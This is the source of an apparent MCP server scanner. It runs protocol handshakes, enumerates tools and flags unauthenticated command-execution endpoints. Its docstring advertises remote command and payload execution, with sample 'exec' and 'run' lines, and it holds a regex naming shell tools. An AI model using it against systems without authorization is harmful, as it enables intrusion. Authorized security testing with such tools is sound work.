#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
mcpscan - MCP (Model Context Protocol) toolkit: discovery, exposure checks and
remote command execution against MCP servers and MCP-adjacent tool APIs.

`scan` performs the JSON-RPC `initialize` handshake against both official HTTP
transports (Streamable HTTP, legacy HTTP+SSE), enumerates tools/resources/prompts
(read-only: `*/list`, never `tools/call`) and fingerprints REST-style tool APIs.

`exec` / `upload` / `run` / `shell` connect to the same server and act through it:
they call the discovered command tool (`tools/call`) or the REST command endpoint,
upload files as base64 chunks and execute payloads (ELF, shell scripts, EXE).

Stdlib only: no pip install required. Drop it on any box with Python 3.8+.

AUTHORIZED TESTING ONLY.
  * `scan` is read-only: no `tools/call`, REST probes use an empty JSON body;
  * `exec`/`upload`/`run` DO execute commands on the target - use them only on
    assets you own or are contracted to test.

Usage:
    python3 mcpscan.py scan -t 192.168.1.142 -p 5000
    python3 mcpscan.py scan --from-nmap scan.xml --jsonl out.jsonl
    python3 mcpscan.py exec -t http://192.168.1.142:5000 -- "id; uname -a"
    python3 mcpscan.py run  -t http://192.168.1.142:5000 ./payload.elf --wait
"""

from __future__ import annotations

import argparse
import base64
import http.client
import ipaddress
import itertools
import json
import os
import re
import socket
import ssl
import sys
import threading
import time
import xml.etree.ElementTree as ET
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from types import SimpleNamespace
from typing import Any, Dict, Iterable, List, Optional, Tuple
from urllib.parse import urlsplit

VERSION = "0.3.2"
UA = "mcpscan/%s (authorized security testing)" % VERSION
PROTO = "2025-06-18"          # MCP revision we negotiate with
MAX_BODY = 256 * 1024
JSON_CT = "application/json"
SSE_CT = "text/event-stream"
RPC_ACCEPT = JSON_CT + ", " + SSE_CT

DEFAULT_PORTS = [
    80, 443, 3000, 3001, 4000, 5000, 5001, 7000, 7860,
    8000, 8001, 8080, 8081, 8443, 8888, 9000, 9090, 9999,
]
TLS_PORTS = {443, 8443, 9443, 10443}

MCP_HTTP_PATHS = ["/mcp", "/", "/rpc", "/api/mcp", "/v1/mcp", "/messages"]
SSE_PATHS = ["/sse", "/mcp/sse", "/events", "/stream"]
HEALTH_PATHS = ["/health", "/healthz", "/api/health", "/status", "/api/status"]
COMMAND_PATHS = [
    "/api/command", "/api/execute", "/api/run", "/command",
    "/execute", "/run", "/api/tools/execute", "/invoke", "/api/invoke",
]
OPENAPI_PATHS = ["/openapi.json", "/swagger.json", "/api-docs"]

DANGEROUS_TOOL_RE = re.compile(
    r"(exec|shell|command|cmd|run|eval|system|spawn|powershell|bash|"
    r"write|delete|upload|download|fetch|http|sql|script)",
    re.I,
)
SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
SEVERITY_LABEL = {"critical": "CRIT", "high": "HIGH", "medium": "MED",
                  "low": "LOW", "info": "INFO"}

# port presets for scan
PORT_PRESETS = {
    "top100": (
        "7,9,13,21,22,23,25,26,37,53,79,80,81,88,106,110,111,113,119,135,139,143,"
        "179,199,389,427,443,444,445,465,513,514,515,543,544,548,554,587,631,646,"
        "873,990,993,995,1025,1026,1027,1080,1110,1433,1521,1720,1723,1755,1900,"
        "2000,2049,2121,2375,2376,2717,3000,3128,3306,3389,3986,4444,4899,5000,"
        "5009,5051,5060,5101,5190,5357,5432,5631,5666,5800,5900,5985,5986,6000,"
        "6379,6646,7070,8000,8008,8009,8080,8081,8443,8888,9000,9090,9100,9200,"
        "9999,10000,11211,27017,32768,49152,49153,49154,49155,49156,49157"
    ),
    "web": "80,81,443,3000,5000,8000,8008,8080,8081,8088,8443,8888,9000,9090,9443,10443",
    "mcp": "3000,3001,4000,5000,5001,7000,7777,7860,8000,8001,8080,8081,8443,8888,9000,9090,9091,9999",
    "all": "1-65535",
}


def resolve_ports(spec: str) -> List[int]:
    spec = (spec or "").strip().lower()
    if spec in PORT_PRESETS:
        spec = PORT_PRESETS[spec]
    return parse_ports(spec)

_id_counter = itertools.count(1)

# extra headers applied to every HTTP request (e.g. Authorization: Bearer ...)
EXTRA_HEADERS: Dict[str, str] = {}
# per-thread Host header override (DNS-rebinding protected servers reject the IP)
_TLS = threading.local()


# --------------------------------------------------------------------------
# small helpers
# --------------------------------------------------------------------------

def eprint(*a: Any) -> None:
    print(*a, file=sys.stderr)


def now() -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%S")


def parse_ports(spec: str) -> List[int]:
    ports: List[int] = []
    for chunk in spec.split(","):
        chunk = chunk.strip()
        if not chunk:
            continue
        if "-" in chunk:
            lo, hi = chunk.split("-", 1)
            ports.extend(range(int(lo), int(hi) + 1))
        else:
            ports.append(int(chunk))
    return sorted({p for p in ports if 0 < p < 65536})


def host_for_url(host: str) -> str:
    return "[%s]" % host if ":" in host and not host.startswith("[") else host


def tcp_open(host: str, port: int, timeout: float) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def expand_targets(items: Iterable[str], ports: List[int]) -> List[Tuple[str, int, str]]:
    """Expand host / host:port / URL / CIDR into (host, port, scheme) tuples."""
    out: List[Tuple[str, int, str]] = []
    for raw in items:
        raw = raw.strip()
        if not raw:
            continue
        if "://" in raw:
            u = urlsplit(raw)
            if not u.hostname:
                continue
            scheme = u.scheme if u.scheme in ("http", "https") else "http"
            port = u.port or (443 if scheme == "https" else 80)
            out.append((u.hostname, port, scheme))
            continue
        if "/" in raw:
            try:
                net = ipaddress.ip_network(raw, strict=False)
            except ValueError:
                eprint("[!] bad CIDR: %s" % raw)
                continue
            for ip in net.hosts():
                for p in ports:
                    out.append((str(ip), p, ""))
            continue
        host, port = raw, None
        if raw.count(":") == 1:
            h, maybe_port = raw.split(":", 1)
            if maybe_port.isdigit():
                host, port = h, int(maybe_port)
        for p in ([port] if port else ports):
            out.append((host, p, ""))
    # de-duplicate, keep order
    seen, uniq = set(), []
    for t in out:
        if t not in seen:
            seen.add(t)
            uniq.append(t)
    return uniq


def targets_from_nmap(path: str) -> List[Tuple[str, int, str]]:
    out: List[Tuple[str, int, str]] = []
    try:
        tree = ET.parse(path)
    except Exception as exc:                                  # noqa: BLE001
        eprint("[!] cannot parse nmap XML %s: %s" % (path, exc))
        return out
    for host_el in tree.getroot().iter("host"):
        addr = ""
        for a in host_el.findall("address"):
            if a.get("addrtype") in ("ipv4", "ipv6"):
                addr = a.get("addr", "")
                break
        if not addr:
            continue
        for port_el in host_el.findall("./ports/port"):
            state = port_el.find("state")
            if state is None or state.get("state") != "open":
                continue
            if port_el.get("protocol") != "tcp":
                continue
            try:
                port = int(port_el.get("portid", "0"))
            except ValueError:
                continue
            svc = port_el.find("service")
            name = (svc.get("name", "") if svc is not None else "") or ""
            tunnel = (svc.get("tunnel", "") if svc is not None else "") or ""
            scheme = "https" if (tunnel == "ssl" or name in ("https", "ssl/http")) else ""
            out.append((addr, port, scheme))
    return out


# --------------------------------------------------------------------------
def targets_from_jsonl(path: str) -> List[Tuple[str, int, str]]:
    out: List[Tuple[str, int, str]] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
            except Exception:                                 # noqa: BLE001
                continue
            host = obj.get("host") or obj.get("ip") or ""
            port = obj.get("port")
            if host and port:
                out.append((str(host), int(port), str(obj.get("scheme", ""))))
    return out


def targets_from_list(path: str) -> List[Tuple[str, int, str]]:
    out: List[Tuple[str, int, str]] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if "://" in line:
                u = urlsplit(line)
                if u.hostname:
                    out.append((u.hostname, u.port or (443 if u.scheme == "https" else 80),
                                u.scheme))
                continue
            if ":" in line:
                host, _, port = line.rpartition(":")
                if port.isdigit():
                    out.append((host, int(port), ""))
    return out


def targets_from_masscan(path: str) -> List[Tuple[str, int, str]]:
    out: List[Tuple[str, int, str]] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split()
            # open tcp 8080 192.168.1.5 1700000000
            if len(parts) >= 4 and parts[0] == "open" and parts[1] in ("tcp", "udp"):
                if parts[1] == "udp":
                    continue
                try:
                    out.append((parts[3], int(parts[2]), ""))
                except ValueError:
                    continue
    return out


# --------------------------------------------------------------------------
# HTTP layer (stdlib only)
# --------------------------------------------------------------------------

@dataclass
class HttpResult:
    ok: bool = False
    status: int = 0
    headers: Dict[str, str] = field(default_factory=dict)
    body: bytes = b""
    error: str = ""
    elapsed: float = 0.0

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")

    def header(self, name: str, default: str = "") -> str:
        return self.headers.get(name.lower(), default)

    def json(self) -> Any:
        try:
            return json.loads(self.text)
        except Exception:                                     # noqa: BLE001
            return None


def _connect(url: str, timeout: float, verify: bool) -> http.client.HTTPConnection:
    u = urlsplit(url)
    host = u.hostname or ""
    port = u.port or (443 if u.scheme == "https" else 80)
    if u.scheme == "https":
        ctx = ssl.create_default_context()
        if not verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        return http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    return http.client.HTTPConnection(host, port, timeout=timeout)


def http_request(url: str, method: str = "GET", headers: Optional[Dict[str, str]] = None,
                 body: Optional[str] = None, timeout: float = 5.0,
                 verify: bool = False, read_limit: int = MAX_BODY,
                 host_header: str = "") -> HttpResult:
    hdrs = {"User-Agent": UA, "Accept": RPC_ACCEPT, "Connection": "close"}
    if headers:
        hdrs.update(headers)
    if EXTRA_HEADERS:
        hdrs.update(EXTRA_HEADERS)
    override = host_header or getattr(_TLS, "host_header", "")
    if override:
        hdrs["Host"] = override
    t0 = time.time()
    try:
        conn = _connect(url, timeout, verify)
        u = urlsplit(url)
        path = u.path or "/"
        if u.query:
            path += "?" + u.query
        payload = body.encode("utf-8") if isinstance(body, str) else body
        conn.request(method, path, body=payload, headers=hdrs)
        resp = conn.getresponse()
        data = resp.read(read_limit)
        hdrs_out = {k.lower(): v for k, v in resp.getheaders()}
        conn.close()
        return HttpResult(True, resp.status, hdrs_out, data, "", time.time() - t0)
    except Exception as exc:                                  # noqa: BLE001
        return HttpResult(False, 0, {}, b"", "%s: %s" % (type(exc).__name__, exc),
                          time.time() - t0)


def parse_sse(text: str) -> List[Dict[str, str]]:
    events: List[Dict[str, str]] = []
    cur: Dict[str, str] = {}
    for line in text.splitlines():
        if line.startswith("event:"):
            cur["event"] = line[6:].strip()
        elif line.startswith("data:"):
            cur["data"] = cur.get("data", "") + line[5:].strip()
        elif line.strip() == "":
            if cur:
                events.append(cur)
                cur = {}
    if cur:
        events.append(cur)
    return events


class SSEStream:
    """Minimal streaming SSE client used to talk to the legacy HTTP+SSE transport."""

    def __init__(self, base: str, path: str, timeout: float = 4.0):
        self.base = base.rstrip("/")
        self.path = path
        self.endpoint: Optional[str] = None
        self.events: List[Dict[str, str]] = []
        self.error = ""
        self._conn: Optional[http.client.HTTPConnection] = None
        self._resp = None
        self._timeout = timeout

    def __enter__(self) -> "SSEStream":
        try:
            self._conn = _connect(self.base + self.path, min(self._timeout, 3.0), False)
            self._conn.request("GET", self.path, headers={
                "User-Agent": UA,
                "Accept": SSE_CT,
                "Cache-Control": "no-cache",
            })
            self._resp = self._conn.getresponse()
        except Exception as exc:                              # noqa: BLE001
            self.error = "%s: %s" % (type(exc).__name__, exc)
            self.close()
        return self

    @property
    def status(self) -> int:
        return getattr(self._resp, "status", 0) or 0

    @property
    def content_type(self) -> str:
        if self._resp is None:
            return ""
        return self._resp.getheader("Content-Type", "") or ""

    @property
    def usable(self) -> bool:
        return self._resp is not None and self.status == 200 and "event-stream" in self.content_type

    def read_events(self, window: float = 3.0, max_events: int = 10) -> List[Dict[str, str]]:
        if not self.usable:
            return self.events
        deadline = time.time() + window
        cur: Dict[str, str] = {}
        while time.time() < deadline and len(self.events) < max_events:
            try:
                line = self._resp.readline()
            except Exception:                                 # noqa: BLE001
                break
            if not line:
                break
            s = line.decode("utf-8", "replace").rstrip("\r\n")
            if s.startswith("event:"):
                cur["event"] = s[6:].strip()
            elif s.startswith("data:"):
                cur["data"] = cur.get("data", "") + s[5:].strip()
            elif s == "":
                if cur:
                    self.events.append(cur)
                    if cur.get("event") == "endpoint":
                        self.endpoint = (cur.get("data") or "").strip()
                    cur = {}
        return self.events

    def read_until_endpoint(self, window: float = 2.0) -> Optional[str]:
        """Read only until the `endpoint` event arrives, without stalling on silence."""
        if not self.usable:
            return self.endpoint
        deadline = time.time() + window
        cur: Dict[str, str] = {}
        while time.time() < deadline and self.endpoint is None:
            try:
                line = self._resp.readline()
            except Exception:                                 # noqa: BLE001
                break
            if not line:
                break
            s = line.decode("utf-8", "replace").rstrip("\r\n")
            if s.startswith("event:"):
                cur["event"] = s[6:].strip()
            elif s.startswith("data:"):
                cur["data"] = cur.get("data", "") + s[5:].strip()
            elif s == "":
                if cur:
                    self.events.append(cur)
                    if cur.get("event") == "endpoint":
                        self.endpoint = (cur.get("data") or "").strip()
                    cur = {}
        return self.endpoint

    def read_next_event(self, window: float = 2.0) -> Optional[Dict[str, str]]:
        """Read exactly one complete SSE event; never drain the stream."""
        if not self.usable:
            return None
        deadline = time.time() + window
        cur: Dict[str, str] = {}
        while time.time() < deadline:
            try:
                line = self._resp.readline()
            except Exception:                                 # noqa: BLE001
                return None
            if not line:
                return None
            s = line.decode("utf-8", "replace").rstrip("\r\n")
            if s.startswith("event:"):
                cur["event"] = s[6:].strip()
            elif s.startswith("data:"):
                cur["data"] = cur.get("data", "") + s[5:].strip()
            elif s == "":
                if cur:
                    self.events.append(cur)
                    if cur.get("event") == "endpoint":
                        self.endpoint = (cur.get("data") or "").strip()
                    return cur
        return None

    def wait_for_id(self, rpc_id: int, window: float = 4.0) -> Optional[Dict[str, Any]]:
        deadline = time.time() + window
        while time.time() < deadline:
            ev = self.read_next_event(window=min(2.0, max(0.2, deadline - time.time())))
            if ev is None:
                time.sleep(0.05)
                continue
            data = ev.get("data") or ""
            if not data:
                continue
            try:
                obj = json.loads(data)
            except Exception:                                 # noqa: BLE001
                continue
            if isinstance(obj, dict) and obj.get("id") == rpc_id:
                return obj
        return None

    def close(self) -> None:
        try:
            if self._conn is not None:
                self._conn.close()
        except Exception:                                     # noqa: BLE001
            pass

    def __exit__(self, *exc_info: Any) -> bool:
        self.close()
        return False


# --------------------------------------------------------------------------
# result model
# --------------------------------------------------------------------------

@dataclass
class Result:
    host: str
    port: int
    base: str = ""
    reachable: bool = False
    kind: str = "unknown"
    confidence: int = 0
    server: str = ""
    server_version: str = ""
    protocol_version: str = ""
    session_id: str = ""
    transport: str = ""
    auth: str = "unknown"
    tools: List[Dict[str, Any]] = field(default_factory=list)
    resources: List[Dict[str, Any]] = field(default_factory=list)
    prompts: List[Dict[str, Any]] = field(default_factory=list)
    health: Dict[str, Any] = field(default_factory=dict)
    endpoints: List[str] = field(default_factory=list)
    server_header: str = ""
    tls: Dict[str, Any] = field(default_factory=dict)
    findings: List[Dict[str, str]] = field(default_factory=list)
    evidence: List[str] = field(default_factory=list)
    error: str = ""

    def add_finding(self, fid: str, severity: str, title: str, detail: str) -> None:
        if any(f["id"] == fid for f in self.findings):
            return
        self.findings.append({"id": fid, "severity": severity,
                              "title": title, "detail": detail})

    def add_evidence(self, line: str) -> None:
        if line not in self.evidence:
            self.evidence.append(line)

    @property
    def url(self) -> str:
        return self.base or ("%s://%s:%d" % ("http", host_for_url(self.host), self.port))

    def as_dict(self) -> Dict[str, Any]:
        return {
            "timestamp": now(),
            "host": self.host,
            "port": self.port,
            "url": self.url,
            "reachable": self.reachable,
            "kind": self.kind,
            "confidence": self.confidence,
            "server": self.server,
            "server_version": self.server_version,
            "protocol_version": self.protocol_version,
            "transport": self.transport,
            "auth": self.auth,
            "session_id": self.session_id,
            "server_header": self.server_header,
            "tls": self.tls,
            "tools": self.tools,
            "resources": self.resources,
            "prompts": self.prompts,
            "health": self.health,
            "endpoints": self.endpoints,
            "findings": self.findings,
            "evidence": self.evidence,
            "access": ("open" if self.auth == "none"
                       else "auth-required" if self.auth == "required" else "unknown"),
            "error": self.error,
        }


# --------------------------------------------------------------------------
# detectors
# --------------------------------------------------------------------------

def rpc_payload(method: str, params: Optional[Dict[str, Any]] = None,
                notify: bool = False) -> str:
    msg: Dict[str, Any] = {"jsonrpc": "2.0", "method": method}
    if not notify:
        msg["id"] = next(_id_counter)
    msg["params"] = params or {}
    return json.dumps(msg)


def init_payload() -> str:
    return json.dumps({
        "jsonrpc": "2.0",
        "id": next(_id_counter),
        "method": "initialize",
        "params": {
            "protocolVersion": PROTO,
            "capabilities": {},
            "clientInfo": {"name": "mcpscan", "version": VERSION},
        },
    })


def jsonrpc_object(res: HttpResult) -> Optional[Dict[str, Any]]:
    """Extract a JSON-RPC object from a JSON or SSE HTTP response."""
    ctype = res.header("content-type").lower()
    if "json" in ctype and "event-stream" not in ctype:
        obj = res.json()
        if isinstance(obj, dict):
            return obj
        return None
    for ev in parse_sse(res.text):
        data = ev.get("data")
        if not data:
            continue
        try:
            obj = json.loads(data)
        except Exception:                                     # noqa: BLE001
            continue
        if isinstance(obj, dict):
            return obj
    return None


def mcp_score(obj: Optional[Dict[str, Any]]) -> Tuple[int, Dict[str, str]]:
    """How MCP-ish is this JSON-RPC response? 0..100 plus extracted metadata."""
    if not isinstance(obj, dict) or obj.get("jsonrpc") != "2.0":
        return 0, {}
    result = obj.get("result")
    if isinstance(result, dict):
        si = result.get("serverInfo") or {}
        meta: Dict[str, str] = {}
        if isinstance(si, dict):
            meta["server"] = str(si.get("name", "") or "")
            meta["server_version"] = str(si.get("version", "") or "")
        proto = result.get("protocolVersion")
        if isinstance(proto, str):
            meta["protocol"] = proto
        if meta.get("server") or meta.get("protocol"):
            return 100, meta
        if "capabilities" in result:
            return 90, meta
    err = obj.get("error")
    if isinstance(err, dict):
        msg = str(err.get("message", "")).lower()
        if "session" in msg:
            return 70, {"note": msg}
        if "initialize" in msg or "protocol" in msg or "method not found" in msg:
            return 45, {"note": msg}
    return 25, {}


def detect_streamable_http(res: Result, timeout: float,
                           paths: Optional[List[str]] = None) -> None:
    """POST JSON-RPC `initialize` to candidate endpoints (Streamable HTTP transport)."""
    for path in (paths or MCP_HTTP_PATHS):
        body = init_payload()
        r = http_request(res.base + path, "POST", headers={
            "Content-Type": JSON_CT,
            "Accept": RPC_ACCEPT,
            "MCP-Protocol-Version": PROTO,
        }, body=body, timeout=timeout)
        if not r.ok:
            continue
        obj = jsonrpc_object(r)
        score, meta = mcp_score(obj)
        if score >= 90:
            res.kind = "mcp-streamable-http"
            res.confidence = score
            res.transport = "streamable-http"
            res.server = meta.get("server", res.server)
            res.server_version = meta.get("server_version", "")
            res.protocol_version = meta.get("protocol", "")
            res.session_id = r.header("mcp-session-id")
            if res.auth == "unknown":
                res.auth = "none"
            res.add_evidence("POST %s -> %d %s" % (path, r.status, r.header("content-type")))
            if res.session_id:
                res.add_evidence("Mcp-Session-Id: %s" % res.session_id[:12] + "...")
            _enumerate_streamable(res, path, timeout)
            return
        if score >= 45 and res.confidence < score:
            res.kind = "json-rpc"
            res.confidence = score
            res.transport = "json-rpc"
            res.add_evidence("POST %s -> %d (JSON-RPC, no MCP initialize)" % (path, r.status))
            if score >= 70:
                res.session_id = r.header("mcp-session-id")


def detect_sse(res: Result, timeout: float,
               paths: Optional[List[str]] = None) -> bool:
    """Legacy HTTP+SSE transport: GET /sse returns `event: endpoint` + data."""
    for path in (paths or SSE_PATHS):
        with SSEStream(res.base, path, timeout=timeout) as stream:
            if not stream.usable:
                continue
            stream.read_until_endpoint(window=min(2.5, timeout))
            if stream.endpoint or any(e.get("data") for e in stream.events):
                res.kind = "mcp-sse"
                res.confidence = 85 if stream.endpoint else 60
                res.transport = "sse"
                res.auth = "none" if stream.endpoint else res.auth
                res.add_evidence("GET %s -> 200 %s (endpoint=%s)" %
                                 (path, stream.content_type, stream.endpoint or "?"))
                if stream.endpoint:
                    res.endpoints.append(stream.endpoint)
                _enumerate_sse(res, path, stream.endpoint, timeout)
                return True
    return False


def _enumerate_streamable(res: Result, path: str, timeout: float) -> None:
    hdrs = {
        "Content-Type": JSON_CT,
        "Accept": RPC_ACCEPT,
        "MCP-Protocol-Version": PROTO,
    }
    if res.session_id:
        hdrs["Mcp-Session-Id"] = res.session_id
    http_request(res.base + path, "POST", headers=hdrs,
                 body=rpc_payload("notifications/initialized", notify=True), timeout=timeout)
    for method, bucket in (("tools/list", res.tools),
                           ("resources/list", res.resources),
                           ("prompts/list", res.prompts)):
        r = http_request(res.base + path, "POST", headers=hdrs,
                         body=rpc_payload(method), timeout=timeout)
        obj = jsonrpc_object(r)
        if not isinstance(obj, dict):
            continue
        result = obj.get("result")
        if isinstance(result, dict):
            key = method.split("/")[0]
            items = result.get(key)
            if isinstance(items, list):
                bucket.extend([x for x in items if isinstance(x, dict)])


def _enumerate_sse(res: Result, sse_path: str, endpoint: Optional[str],
                   timeout: float) -> None:
    if not endpoint:
        return
    # endpoint may be absolute or relative to the SSE origin
    if endpoint.startswith("http"):
        post_url = endpoint
    else:
        post_url = res.base + ("" if endpoint.startswith("/") else "/") + endpoint
    with SSEStream(res.base, sse_path, timeout=timeout) as stream:
        if not stream.usable:
            return
        stream.read_until_endpoint(window=min(2.5, timeout))
        ep = stream.endpoint or endpoint
        if ep.startswith("http"):
            post_url = ep
        else:
            post_url = res.base + ("" if ep.startswith("/") else "/") + ep
        payload = json.loads(init_payload())
        r = http_request(post_url, "POST", headers={"Content-Type": JSON_CT},
                         body=json.dumps(payload), timeout=timeout)
        if not r.ok:
            return
        obj = stream.wait_for_id(payload["id"], window=min(4.0, timeout))
        if isinstance(obj, dict) and isinstance(obj.get("result"), dict):
            res.auth = "none"
            si = obj["result"].get("serverInfo") or {}
            if isinstance(si, dict):
                res.server = res.server or str(si.get("name", ""))
                res.server_version = res.server_version or str(si.get("version", ""))
            res.protocol_version = res.protocol_version or str(
                obj["result"].get("protocolVersion", ""))
        for method, bucket in (("tools/list", res.tools),
                               ("resources/list", res.resources),
                               ("prompts/list", res.prompts)):
            msg = json.loads(rpc_payload(method))
            http_request(post_url, "POST", headers={"Content-Type": JSON_CT},
                         body=json.dumps(msg), timeout=timeout)
            obj = stream.wait_for_id(msg["id"], window=min(3.0, timeout))
            if isinstance(obj, dict) and isinstance(obj.get("result"), dict):
                items = obj["result"].get(method.split("/")[0])
                if isinstance(items, list):
                    bucket.extend([x for x in items if isinstance(x, dict)])


def detect_json_rpc(res: Result, timeout: float) -> None:
    """Catch bare JSON-RPC endpoints that are not speaking full MCP yet."""
    for path in ("/", "/rpc", "/api", "/jsonrpc"):
        r = http_request(res.base + path, "POST", headers={"Content-Type": JSON_CT},
                         body=rpc_payload("ping"), timeout=timeout)
        obj = jsonrpc_object(r)
        score, _ = mcp_score(obj)
        if score >= 25 or (isinstance(obj, dict) and obj.get("jsonrpc") == "2.0"):
            res.kind = "json-rpc"
            res.confidence = max(res.confidence, 40)
            res.transport = "json-rpc"
            res.add_evidence("POST %s -> %d (JSON-RPC)" % (path, r.status))
            return


def openapi_command_paths(spec: Any) -> List[Tuple[str, str]]:
    """Return (path, arg_name) pairs for OpenAPI endpoints that run commands."""
    paths = spec.get("paths") if isinstance(spec, dict) else None
    if not isinstance(paths, dict):
        return []
    hints = ("run_command", "execute", "exec", "shell", "command", "run")
    found: List[Tuple[str, str]] = []
    for path, operations in paths.items():
        name = path.strip("/").lower()
        post = (operations or {}).get("post") or {}
        schema = ((((post.get("requestBody") or {}).get("content") or {})
                   .get("application/json") or {}).get("schema") or {})
        ref = str(schema.get("$ref", "")).split("/")[-1]
        if ref:
            schema = ((spec.get("components") or {}).get("schemas") or {}).get(ref) or {}
        props = schema.get("properties") or {}
        arg = next((key for key in COMMAND_ARG_KEYS if key in props), "")
        if arg and (any(hint in name for hint in hints)
                    or arg in ("command", "cmd", "script", "shell_command")):
            found.append((path, arg))
    return found


def detect_rest_bridge(res: Result, timeout: float, active: bool, fast: bool = False) -> None:
    """Fingerprint REST wrappers around MCP servers (e.g. Kali tools API)."""
    health: Dict[str, Any] = {}
    health_path = ""
    for path in (HEALTH_PATHS[:2] if fast else HEALTH_PATHS):
        r = http_request(res.base + path, "GET", timeout=timeout)
        if r.ok and r.status == 200 and "json" in r.header("content-type").lower():
            body = r.json()
            if isinstance(body, dict) and body:
                health, health_path = body, path
                break

    openapi_paths: List[str] = []
    openapi_spec: Any = None
    for path in ([] if fast else OPENAPI_PATHS):
        r = http_request(res.base + path, "GET", timeout=timeout)
        if r.ok and r.status == 200:
            body = r.json()
            if isinstance(body, dict) and isinstance(body.get("paths"), dict):
                openapi_spec = body
                openapi_paths = list(body["paths"].keys())
                res.add_evidence("GET %s -> OpenAPI with %d paths" %
                                 (path, len(openapi_paths)))
                break

    command_paths = [item[0] for item in openapi_command_paths(openapi_spec)]
    candidates = list(dict.fromkeys((COMMAND_PATHS[:2] if fast else COMMAND_PATHS)
                                    + command_paths))
    command_hits: List[Dict[str, str]] = []
    for path in candidates:
        if path in ("/health", "/healthz", "/status"):
            continue
        r = http_request(res.base + path, "OPTIONS", timeout=timeout)
        allow = r.header("allow").upper()
        if not (r.ok and "POST" in allow):
            continue
        hit = {"path": path, "allow": allow, "schema": "", "status": str(r.status)}
        if active:
            # empty body: a validation error proves the endpoint parses a payload,
            # without ever submitting an actual command
            p = http_request(res.base + path, "POST",
                             headers={"Content-Type": JSON_CT}, body="{}", timeout=timeout)
            hit["status"] = str(p.status)
            body = p.json()
            msg = ""
            if isinstance(body, dict):
                msg = str(body.get("error") or body.get("message") or body.get("detail") or "")
            hit["schema"] = msg[:160]
            if p.status in (401, 403):
                res.auth = "required"
        if hit["status"] not in ("401", "403") and res.auth == "unknown":
            res.auth = "none"
        command_hits.append(hit)
        res.endpoints.append(path)

    tool_inventory = _tool_inventory(health)
    if not (health or command_hits or openapi_paths):
        return

    res.health = health if isinstance(health, dict) else {}
    if health_path:
        res.add_evidence("GET %s -> 200 %s" % (health_path, health.get("message", "")[:80]))

    rest_kind, rest_conf, rest_transport = "", 0, ""
    if openapi_paths:
        rest_kind, rest_conf, rest_transport = "mcp-rest-bridge", 65, "rest-openapi"
        for path in openapi_paths:
            if path not in res.endpoints:
                res.endpoints.append(path)
        res.add_evidence("OpenAPI tools: %s" % ", ".join(openapi_paths[:8]))
    elif command_hits:
        rest_kind, rest_conf, rest_transport = "mcp-rest-bridge", 60, "rest"
    elif tool_inventory:
        rest_kind, rest_conf, rest_transport = "mcp-rest-bridge", 40, "rest-health"
    # never downgrade a confirmed MCP protocol handshake to a REST guess
    if rest_kind and rest_conf > res.confidence:
        res.kind, res.confidence, res.transport = rest_kind, rest_conf, rest_transport
        if openapi_spec:
            title = str((openapi_spec.get("info") or {}).get("title") or "").strip()
            if title:
                res.server = res.server or title
        res.server = res.server or _guess_name(health) or "tool-api"

    if command_hits:
        for hit in command_hits:
            res.add_evidence("POST %s -> %s %s" % (hit["path"], hit["status"], hit["schema"]))
            res.add_finding(
                "TOOL-002", "critical",
                "Unauthenticated command-execution endpoint",
                "%s accepts POST with a command payload and does not require "
                "authentication (empty-body probe returned %s: %s). "
                "Treat as remote code execution." % (hit["path"], hit["status"],
                                                     hit["schema"] or "no error text"),
            )
    elif openapi_paths and not fast:
        res.add_finding("TOOL-005", "info", "REST tool API exposed",
                        "%d OpenAPI endpoints without authentication: %s"
                        % (len(openapi_paths), ", ".join(openapi_paths[:8])))
    if tool_inventory:
        res.add_finding(
            "TOOL-003", "low",
            "Tool inventory disclosure",
            "Health endpoint reveals installed tooling: %s" %
            ", ".join(tool_inventory[:12]),
        )


def _tool_inventory(health: Any) -> List[str]:
    names: List[str] = []
    if not isinstance(health, dict):
        return names
    for key, value in health.items():
        if "tool" in key.lower() and isinstance(value, dict):
            names.extend([str(k) for k, v in value.items() if v])
        elif "tool" in key.lower() and isinstance(value, list):
            names.extend([str(x) for x in value])
    return names


def _guess_name(health: Any) -> str:
    if not isinstance(health, dict):
        return ""
    for key in ("message", "name", "server", "service"):
        value = health.get(key)
        if isinstance(value, str) and value:
            return value[:80]
    return ""


# --------------------------------------------------------------------------
# auth-gated MCP fingerprint
# --------------------------------------------------------------------------

def detect_auth_mcp(res: Result, timeout: float) -> bool:
    """Recognise MCP servers that answer 401/403 but still leak MCP semantics.

    Two real-world patterns:
      * x64dbg MCP: every route -> 401 {"error":"Unauthorized"}, but CORS
        advertises `Mcp-Session-Id` in Allow-Headers / Expose-Headers.
      * MCP Java SDK: error payload names
        `HttpServletStreamableServerTransportProvider` / `McpError`.
    """
    probes = [("POST /mcp", http_request(res.base + "/mcp", "POST", headers={
        "Content-Type": JSON_CT, "Accept": RPC_ACCEPT,
        "MCP-Protocol-Version": PROTO,
    }, body=init_payload(), timeout=timeout)),
              ("OPTIONS /", http_request(res.base + "/", "OPTIONS", timeout=timeout))]
    score = 0
    evidence: List[str] = []
    server = ""
    for label, resp in probes:
        if not resp.ok:
            continue
        blob = (json.dumps(resp.headers) + " " + resp.text[:6000]).lower()
        if "mcp-session-id" in blob:
            score += 50
            evidence.append("%s -> %d, advertises Mcp-Session-Id" % (label, resp.status))
        if "httpservletstreamableservertransportprovider" in blob or "io.modelcontextprotocol" in blob:
            score += 40
            server = server or "mcp-java-sdk"
            evidence.append("%s -> MCP Java SDK transport" % label)
        if '"jsonrpcerror"' in blob or "mcperror" in blob:
            score += 20
        if resp.status in (401, 403):
            score += 20
            res.auth = "required"
    if score < 60:
        return False
    res.kind = "mcp-auth-required"
    res.confidence = min(100, score)
    res.transport = "streamable-http (auth-gated)"
